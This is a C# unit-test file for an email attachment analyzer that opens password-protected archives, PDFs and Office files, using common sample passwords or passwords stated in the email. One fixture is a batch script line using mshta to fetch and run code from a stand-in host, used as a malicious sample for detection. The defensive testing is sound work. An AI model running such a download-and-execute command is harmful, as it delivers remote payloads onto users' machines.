using System.IO.Compression;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Archives with a password that is not a secret: the email names it, or it is the usual one for samples.</summary>
public sealed class ProtectedArchiveTests
{
    private const string Script = "@echo off\r\nmshta https://files.sign-in.example.net/a\r\n";
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    private static byte[] Zip(string password, ZipEncryptionMethod method, params (string Name, string Text)[] files)
    {
        var archive = new MemoryStream();
        using (var zip = new ZipArchive(archive, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, text) in files)
            {
                using var writer = new StreamWriter(zip.CreateEntry(name, password, method).Open());
                writer.Write(text);
            }
        }

        return archive.ToArray();
    }

    private static byte[] Sample(string name) => File.ReadAllBytes(Path.Combine(AppContext.BaseDirectory, "Samples", name));

    private static StaticArtifactAnalysisResult Email(string body, string name, byte[] file, AnalysisBudget? budget = null) => Analyzer.Analyze("a.eml", Encoding.UTF8.GetBytes(
        $"From: Ann <ann@garden-club.org>\r\nTo: bo@contoso.com\r\nSubject: Invoice\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<html><body>{body}</body></html>\r\n" +
        $"--b\r\nContent-Type: application/octet-stream\r\nContent-Disposition: attachment; filename=\"{name}\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{Convert.ToBase64String(file)}\r\n--b--\r\n"), depth: 0, budget ?? new AnalysisBudget());

    [Theory]
    [InlineData("infected", ZipEncryptionMethod.ZipCrypto)]
    [InlineData("infected", ZipEncryptionMethod.Aes256)]
    [InlineData("1234", ZipEncryptionMethod.Aes128)]
    public void SampleWithTheUsualPassword_IsOpened(string password, ZipEncryptionMethod method)
    {
        var result = Analyzer.Analyze("sample.zip", Zip(password, method, ("note.txt", "Garden"), ("start.bat", Script)));

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains(result.Attachments!, a => a.FileName == "start.bat" && a.Verdict == ThreatVerdict.Suspicious);
        Assert.Contains(result.Findings, f => f.Contains($"was opened with '{password}'."));
        Assert.DoesNotContain(result.Findings, AnalysisGap.IsIn);
    }

    [Theory]
    [InlineData("The password is Garden#7")]
    [InlineData("Password: <b>Garden#7</b>.")]
    [InlineData("Open the file with this code: \u201CGarden#7\u201D")]
    [InlineData("Pass<span>word</span> for the archive - Garden#7, valid today")]
    [InlineData("Das Passwort lautet Garden#7")]
    public void PasswordInTheEmail_OpensTheAttachment(string body)
    {
        foreach (var (name, file) in new[]
        {
            ("invoice.zip", Zip("Garden#7", ZipEncryptionMethod.Aes256, ("invoice.txt", "Garden club invoice."))), ("invoice.7z", Sample("protected-7z.7z")), ("invoice.7z", Sample("protected-names-7z.7z"))
        })
        {
            var archive = Assert.Single(Email(body, name, file).Attachments!);

            Assert.Contains(archive.Attachments!, a => a is { FileName: "invoice.txt", Verdict: ThreatVerdict.Benign });
            Assert.Contains(archive.Findings, f => f.Contains("was opened with 'Garden#7', which the email names."));
        }
    }

    [Theory]
    [InlineData("protected-rc4.pdf")]
    [InlineData("protected-aes-128.pdf")]
    [InlineData("protected-aes-r5.pdf")]
    [InlineData("protected-aes-256.pdf")]
    public void PdfWithThePasswordInTheEmail_IsRead(string sample)
    {
        var opened = Assert.Single(Email("The password is Garden#7", "invoice.pdf", Sample(sample)).Attachments!);
        var closed = Assert.Single(Email("The invoice is attached.", "invoice.pdf", Sample(sample)).Attachments!);

        Assert.Contains(opened.CarvedIocs, i => i.Value.StartsWith("https://collect.sign-in.", StringComparison.Ordinal));
        Assert.Contains(opened.Findings, f => f.Contains("was opened with 'Garden#7', which the email names."));
        Assert.DoesNotContain(opened.Findings, AnalysisGap.IsIn);
        Assert.Equal(ThreatVerdict.Unknown, closed.Verdict);
    }

    [Fact]
    public void OfficeFileWithThePasswordInTheEmail_IsRead()
    {
        var opened = Assert.Single(Email("The password is Garden#7", "plan.docx", Sample("protected.docx")).Attachments!);

        Assert.Contains(opened.CarvedIocs, i => i.Value.StartsWith("https://collect.sign-in.", StringComparison.Ordinal));
        Assert.Contains(opened.Findings, f => f.Contains("was opened with 'Garden#7', which the email names."));
        Assert.Equal(ThreatVerdict.Unknown, Assert.Single(Email("The plan is attached.", "plan.docx", Sample("protected.docx")).Attachments!).Verdict);
    }

    [Fact]
    public void UnknownPassword_LeavesAGap()
    {
        foreach (var (name, file) in new[]
        {
            ("a.zip", Zip("Garden#7", ZipEncryptionMethod.ZipCrypto, ("invoice.txt", new string('a', 5000)))), ("a.zip", Zip("Garden#7", ZipEncryptionMethod.Aes256, ("invoice.txt", "a"))), ("a.7z", Sample("protected-7z.7z")), ("a.7z", Sample("protected-names-7z.7z"))
        })
        {
            var result = Email("The invoice is attached. The password follows in another message.", name, file);

            Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
            Assert.Contains(Assert.Single(result.Attachments!).Findings, f => f.Contains("without a password") && AnalysisGap.IsIn(f));
        }
    }

    /// <summary>
    /// The parts of an archive can have different passwords. What is only stored comes out of every one, as something else, and
    /// this can even look like a picture.
    /// </summary>
    [Fact]
    public void ArchiveWithTwoPasswords_IsReadOrLeavesAGap()
    {
        var file = Sample("protected-two-passwords.7z");
        var opened = Assert.Single(Email("The password is Rosebud9", "a.7z", file).Attachments!);
        var closed = Analyzer.Analyze("a.7z", file);

        Assert.Contains(opened.Findings, f => f.Contains("'infected' and 'Rosebud9', which the email names"));
        Assert.True(opened.Verdict is ThreatVerdict.Malicious or ThreatVerdict.Suspicious, opened.Verdict.ToString());
        Assert.Equal(ThreatVerdict.Unknown, closed.Verdict);
        Assert.Contains(closed.Findings, f => f.Contains("without a password") && AnalysisGap.IsIn(f));
    }

    /// <summary>Behind the encryption, the files are only stored, or a filter for programs comes first.</summary>
    [Theory]
    [InlineData("protected-stored.7z", "Rosebud9")]
    [InlineData("protected-filter.7z", "infected")]
    public async Task OtherKindsOfArchives_AreOpened(string sample, string password)
    {
        var result = await Analyzer.AnalyzeInTurnAsync("a.7z", Sample(sample), password: password);

        Assert.NotEmpty(result.Attachments!);
        Assert.DoesNotContain(result.Findings, f => f.Contains("without a password") || f.Contains("could not be read"));
    }

    [Fact]
    public void LargeSample_IsOpened()
    {
        var content = new byte[9 * 1024 * 1024];
        new Random(1).NextBytes(content);
        foreach (var method in new[] { ZipEncryptionMethod.ZipCrypto, ZipEncryptionMethod.Aes256 })
        {
            var archive = new MemoryStream();
            using (var zip = new ZipArchive(archive, ZipArchiveMode.Create, leaveOpen: true))
            {
                using var stream = zip.CreateEntry("a.bin", CompressionLevel.NoCompression, "infected", method).Open();
                stream.Write(content);
            }

            Assert.Contains(Analyzer.Analyze("a.zip", archive.ToArray()).Findings, f => f.Contains("was opened with 'infected'"));
        }
    }

    /// <summary>Files in front that cost much must not keep the one with Excel's own password from being opened.</summary>
    [Fact]
    public void ManyProtectedFiles_ShareOneLimitWithoutHidingOthers()
    {
        var clock = TimeLimit.Start();
        var decoys = Enumerable.Range(0, 15).Select(i => ($"a{i:00}.docx", Sample("protected.docx")));
        var archive = new MemoryStream();
        using (var zip = new ZipArchive(archive, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, file) in decoys.Append(("z.xlsx", Sample("builtin-password-2010.xlsx"))))
            {
                using var stream = zip.CreateEntry(name).Open();
                stream.Write(file);
            }
        }

        // The limit on the work is meant here, and not the one on the time, which a busy machine reaches with little work
        var patient = new AnalysisBudget { MaxDuration = TimeSpan.FromMinutes(5) };
        var result = Assert.Single(Email("password: a b c d e f g", "a.zip", archive.ToArray(), patient).Attachments!);

        Assert.Contains(result.Attachments!, a => a.FileName == "z.xlsx" && a.Verdict == ThreatVerdict.Suspicious);
        TimeLimit.Check(clock, seconds: 10);

        var budget = new AnalysisBudget { HashRoundsLeft = 100 };
        Assert.False(budget.TakeHashRounds(int.MaxValue));
        Assert.True(budget.TakeHashRounds(100));
        Assert.False(budget.TakeHashRounds(1));
    }

    /// <summary>It is not written into the case, because it can be one that is used elsewhere as well.</summary>
    [Theory]
    [InlineData("protected-7z.7z")]
    [InlineData("protected-aes-256.pdf")]
    [InlineData("protected.docx")]
    public async Task EnteredPassword_OpensTheFileAndIsNotRepeated(string sample)
    {
        var result = await Analyzer.AnalyzeInTurnAsync(sample, Sample(sample), password: "Garden#7");

        Assert.NotEqual(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains("was opened with"));
        Assert.DoesNotContain("Garden#7", System.Text.Json.JsonSerializer.Serialize(result, NineLives.Core.Serialization.NineLivesJsonContext.Default.StaticArtifactAnalysisResult));
    }

    /// <summary>The older method accepts every 256th password at first.</summary>
    /// <summary>A typing error must not look like a file that nobody can open.</summary>
    [Fact]
    public async Task WrongPassword_IsNamedAsTheReason()
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor());
        var file = await File.ReadAllBytesAsync(Path.Combine(AppContext.BaseDirectory, "Samples", "protected-7z.7z"));
        const string Wrong = "The password that was entered does not open the file";
        foreach (var sample in new[] { "protected-aes-256.pdf", "protected.docx" })
        {
            var other = await File.ReadAllBytesAsync(Path.Combine(AppContext.BaseDirectory, "Samples", sample));
            Assert.StartsWith(Wrong, (await analyzer.AnalyzeInTurnAsync(sample, other, password: "gardn")).Findings[0]);
            Assert.DoesNotContain((await analyzer.AnalyzeInTurnAsync(sample, other, password: "Garden#7")).Findings, f => f.StartsWith(Wrong, StringComparison.Ordinal));
        }

        // The right one for one of two files is no typing error
        using var two = new MemoryStream();
        using (var zip = new ZipArchive(two, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var number in new[] { 7, 8 })
            {
                using var entry = zip.CreateEntry($"{number}.zip").Open();
                entry.Write(Zip($"Garden#{number}", ZipEncryptionMethod.Aes256, ("a.txt", "Garden")));
            }
        }

        Assert.DoesNotContain((await analyzer.AnalyzeInTurnAsync("two.zip", two.ToArray(), password: "Garden#7")).Findings, f => f.StartsWith(Wrong, StringComparison.Ordinal));

        Assert.StartsWith(Wrong, (await analyzer.AnalyzeInTurnAsync("a.7z", file, password: "gardn")).Findings[0]);
        Assert.DoesNotContain((await analyzer.AnalyzeInTurnAsync("a.7z", file)).Findings, f => f.StartsWith(Wrong, StringComparison.Ordinal));
        Assert.DoesNotContain((await analyzer.AnalyzeInTurnAsync("a.txt", "garden"u8.ToArray(), password: "not needed")).Findings, f => f.StartsWith(Wrong, StringComparison.Ordinal));
    }

    [Fact]
    public void PasswordThatOnlySeemsToFit_IsNotTaken()
    {
        for (var i = 0; i < 300; i++)
        {
            using var zip = new ZipArchive(new MemoryStream(Zip($"Garden#{i}", ZipEncryptionMethod.ZipCrypto, ("a.txt", "Garden"))));

            Assert.Null(ArchivePasswords.FindFor(zip, new AnalysisBudget()));
            Assert.Equal($"Garden#{i}", ArchivePasswords.FindFor(zip, new AnalysisBudget { Passwords = [$"Garden#{i}"] }));
        }
    }

    /// <summary>Whoever writes the archive decides how long the key takes.</summary>
    [Fact]
    public void SlowKeysAndManyPasswords_TakeLimitedTime()
    {
        var clock = TimeLimit.Start();
        var slow = Sample("protected-7z.7z");
        for (var i = 0; i < slow.Length - 4; i++)
        {
            // The settings of the encryption: 2 to the power of 19 rounds become 2 to the power of 22
            if (slow.AsSpan(i, 4).SequenceEqual((ReadOnlySpan<byte>)[0x06, 0xF1, 0x07, 0x01]))
            {
                slow[i + 5] = (byte)((slow[i + 5] & 0xC0) | 22);
            }
        }

        Assert.Equal(ThreatVerdict.Unknown, Email(string.Concat(Enumerable.Range(0, 5000).Select(i => $"<p>password: a{i}</p>")), "a.7z", slow).Verdict);
        TimeLimit.Check(clock, seconds: 10);
    }
}
